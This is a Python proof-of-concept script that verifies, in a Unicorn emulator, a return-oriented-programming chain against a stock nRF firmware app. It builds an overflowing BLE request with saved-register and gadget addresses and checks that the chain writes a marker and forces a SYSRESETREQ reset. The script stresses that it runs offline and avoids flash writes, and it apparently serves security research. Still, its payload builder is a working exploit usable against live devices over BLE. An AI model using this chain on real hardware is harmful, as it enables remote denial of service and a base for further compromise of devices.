#!/usr/bin/env python3
"""Offline verification of the non-persistent L508 nRF ROP marker+reset variant.

STRICTLY OFFLINE. Uses real stock nRF app 0.116 bytes in Unicorn 2.1.4 via the
corrected chain in tools/poc_nrf_rop.py, but changes the final ROP target from
the infinite safe loop to a benign RAM marker write followed by the real app
reset sequence at 0x2c816 (W 0x13 handler: AIRCR = 0x05FA0004 SYSRESETREQ).

The variant uses NO flash writes, NO SVC instructions, and NO persistent state:
  - marker write: [0x200068b0] = 0x200068a4 (DATA_AREA+0xac, fixed Q26 scratch)
  - branch through slot [0x200068a4] = 0x0002c817 (Thumb reset entry)
  - reset code at 0x2c816 executes real app bytes:
        dsb; ldr r0,=0xE000ED0C; ldr r1,[r0]; ldr r2,=0x05FA0004;
        and r1,#0x700; orrs r1,r2; str r1,[r0]; dsb
    then hardware resets; the trailing `nop; b .` wait-loop is only reached if
    SYSRESETREQ fails. Offline we stop right after the AIRCR store+dsb to avoid
    emulating an infinite wait loop.

Checks:
  - Q 0x22 priming response bytes and saved r4/LR mapping match the live
    read-only check (node 20 00 df 94 02 00 00 00 00 00).
  - Q 0x26 chunk_len=256 overwrite takes saved r4/LR from response[5..12].
  - Real stack copy / pop / write-and-jump gadgets execute from app bytes.
  - Marker is written, reset entry 0x2c816 is reached, AIRCR receives
    0x05FA0004, and the infinite loop 0x3380c is never reached.
  - No SVC instruction executes; every data write is RAM or AIRCR only.
  - Payload works with both stack tops 0x20009600 and 0x20007900, and with
    undefined bytes after the 175-byte live BLE write set to 0xaa.
"""
from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_MEM_WRITE, UC_PROT_ALL
from unicorn.arm_const import UC_ARM_REG_PC

import poc_nrf_rop as rop

RESET_CODE = 0x0002C816          # real W 0x13 AIRCR SYSRESETREQ sequence
RESET_AFTER_STORE = 0x0002C82C   # instruction after str AIRCR + dsb (before wait loop)
AIRCR_ADDR = 0xE000ED0C
AIRCR_EXPECT = 0x05FA0004
MARKER_ADDR = rop.DATA_AREA + 0xAC   # 0x200068b0, free fixed Q26 scratch
MARKER_VALUE = rop.MARKER_LOOP_SLOT  # 0x200068a4
LIVE_WIRE_LEN = 175                   # request bytes 0..174 cover all chain fields
FLASH_START = 0x00000000
FLASH_END = 0x20000000


def build_reset_payload() -> bytes:
    req = rop._build_q26_base()
    struct.pack_into(
        "<IIIIII", req, 147,
        MARKER_ADDR,          # pop r0: marker address
        MARKER_VALUE,         # pop r1: fixed slot holding reset target
        0,                    # pop r2
        0,                    # pop r3
        0,                    # pop r4
        rop.G_WRITE_AND_JUMP | 1,  # pop pc: marker write then branch through [r1]
    )
    struct.pack_into("<I", req, 171, RESET_CODE | 1)  # DATA_AREA[0xa0] = reset entry
    return bytes(req)


def run_chain(stack_top: int, payload: bytes, *, dirty_tail: bool) -> dict:
    emu = rop.RopEmu()
    emu.reset_ram()
    emu.install_common_stubs()
    # Map the Cortex-M SCS page containing AIRCR for the real reset store.
    try:
        emu.uc.mem_map(0xE000E000, 0x1000, UC_PROT_ALL)
    except Exception:
        pass
    emu.write(AIRCR_ADDR, struct.pack("<I", 0))
    # Restore handler code is in flash and uses literals at 0x2c858/0x2c85c.
    assert struct.unpack("<I", emu.mem(0x2C858, 4))[0] == AIRCR_ADDR
    assert struct.unpack("<I", emu.mem(0x2C85C, 4))[0] == AIRCR_EXPECT

    node = rop.make_node(rop.G_DISPATCH)
    resp = rop.prime_q22_response(emu, stack_top, node)
    assert resp[8] == 0x20
    assert resp[9:13] == bytes.fromhex("df 94 02 00")
    assert struct.unpack_from("<I", resp, 5)[0] == 0x20006813
    assert struct.unpack_from("<I", resp, 9)[0] == 0x000294DF

    assert len(payload) >= LIVE_WIRE_LEN
    wire = payload[:LIVE_WIRE_LEN]
    if dirty_tail:
        # Simulate arbitrary/undefined bytes beyond the actual 175-byte BLE write
        # in the nRF payload buffer that FUN_00030280 copies (0xfe bytes).
        sim_req = wire + b"\xaa" * (0xFE - len(wire))
    else:
        sim_req = payload
    data = rop.run_q26_request(emu, stack_top, sim_req)
    assert data[248:252] == resp[5:9]
    assert data[252:256] == resp[9:13]

    saved_r4, saved_lr = rop.run_frame_builder_to_gadget(emu, stack_top)
    assert saved_r4 == 0x20006813 and saved_lr == 0x000294DF

    # Track SVC instructions and all data writes during the final chain.
    svcs: list[tuple[int, int]] = []
    writes: list[tuple[int, int, int]] = []

    def code_guard(uc, address, size, user_data):
        try:
            ins = int.from_bytes(uc.mem_read(address, 2), "little")
        except Exception:
            return
        if (ins & 0xFF00) == 0xDF00:
            svcs.append((address, ins))

    def mem_write_guard(uc, access, address, size, value, user_data):
        writes.append((address, size, value))

    emu.uc.hook_add(rop.UC_HOOK_CODE, code_guard)
    emu.uc.hook_add(UC_HOOK_MEM_WRITE, mem_write_guard)

    emu.trace.clear()
    end = emu.run(rop.G_DISPATCH, RESET_AFTER_STORE, max_steps=400000)
    assert end == RESET_AFTER_STORE, f"stopped at 0x{end:08x}, expected 0x{RESET_AFTER_STORE:08x}"

    marker = struct.unpack("<I", emu.mem(MARKER_ADDR, 4))[0]
    slot = struct.unpack("<I", emu.mem(MARKER_VALUE, 4))[0]
    aircr = struct.unpack("<I", emu.mem(AIRCR_ADDR, 4))[0]
    assert marker == MARKER_VALUE, hex(marker)
    assert slot == (RESET_CODE | 1), hex(slot)
    assert aircr == AIRCR_EXPECT, f"AIRCR=0x{aircr:08x}"

    important = [
        rop.G_DISPATCH, rop.F_STACKCOPY, rop.BLOCK_COPY,
        rop.G_POP_R0_R1_R2_R3_R4_PC, rop.G_WRITE_AND_JUMP, RESET_CODE,
    ]
    for a in important:
        assert a in emu.trace, f"0x{a:08x} not in trace"
    assert rop.G_SAFE_LOOP not in emu.trace

    # No SVC executed anywhere (including no flash write/erase wrappers).
    assert not svcs, f"SVC executed: {svcs}"
    assert rop.SVC_FLASH_WRITE not in emu.trace
    assert rop.SVC_PAGE_ERASE not in emu.trace

    # Every data write in the chain is RAM or AIRCR; no flash writes.
    for addr, size, _val in writes:
        if FLASH_START <= addr < FLASH_END and addr != AIRCR_ADDR:
            raise AssertionError(f"unexpected non-RAM write at 0x{addr:08x} size={size}")
        if addr == AIRCR_ADDR:
            assert size == 4

    # Confirm the reset wait-loop was not reached (we stopped right before it).
    assert emu.pc() == RESET_AFTER_STORE
    # And the reset wait loop is genuine app code bytes: nop; b 0x2c82c.
    wait = emu.mem(RESET_AFTER_STORE, 4)
    assert wait[:4] == bytes.fromhex("00 bf fd e7"), wait.hex(" ")

    return {
        "resp": resp,
        "marker": marker,
        "slot": slot,
        "aircr": aircr,
        "writes": writes,
        "stubs": list(emu.stub_calls),
        "trace_ok": important,
        "wire_len": len(wire),
    }


def main() -> int:
    print("poc_nrf_rop_reset.py — offline marker+controlled-reset ROP verification")
    print("real app bytes:", rop.APP_BIN)
    payload = build_reset_payload()
    print(f"Q26 payload length={len(payload)}, live BLE write length={LIVE_WIRE_LEN}")
    print(f"marker @ 0x{MARKER_ADDR:08x} = 0x{MARKER_VALUE:08x}")
    print(f"reset target slot @ 0x{MARKER_VALUE:08x} = 0x{RESET_CODE | 1:08x}")
    print(f"AIRCR @ 0x{AIRCR_ADDR:08x} expected 0x{AIRCR_EXPECT:08x}")

    r1 = run_chain(0x20009600, payload, dirty_tail=False)
    print("PASS stack_top=0x20009600 tail=zeros")
    r2 = run_chain(0x20007900, payload, dirty_tail=False)
    print("PASS stack_top=0x20007900 tail=zeros")
    r3 = run_chain(0x20009600, payload, dirty_tail=True)
    print("PASS stack_top=0x20009600 tail=0xaa (simulated undefined BLE tail)")
    assert r1["marker"] == r2["marker"] == r3["marker"] == MARKER_VALUE
    assert r1["aircr"] == r2["aircr"] == r3["aircr"] == AIRCR_EXPECT

    print(f"Q 0x22 priming response: {r1['resp'].hex(' ')}")
    print(f"saved r4=0x20006813 saved LR=0x000294df")
    print(f"trace hit: dispatch 0x{rop.G_DISPATCH:08x}, stackcopy 0x{rop.F_STACKCOPY:08x}, "
          f"block_copy 0x{rop.BLOCK_COPY:08x}, pop 0x{rop.G_POP_R0_R1_R2_R3_R4_PC:08x}, "
          f"write/jump 0x{rop.G_WRITE_AND_JUMP:08x}, reset 0x{RESET_CODE:08x}")
    print(f"marker 0x{MARKER_ADDR:08x}=0x{r1['marker']:08x}; "
          f"slot 0x{MARKER_VALUE:08x}=0x{r1['slot']:08x}; "
          f"AIRCR=0x{r1['aircr']:08x}")
    print("No SVC instructions executed; no flash writes; safe loop 0x3380c not reached.")
    print("Controlled reset = real W 0x13 AIRCR SYSRESETREQ write; stopped before the")
    print("post-reset wait loop, which real hardware leaves immediately on SYSRESETREQ.")
    print("ALL OFFLINE CHECKS PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
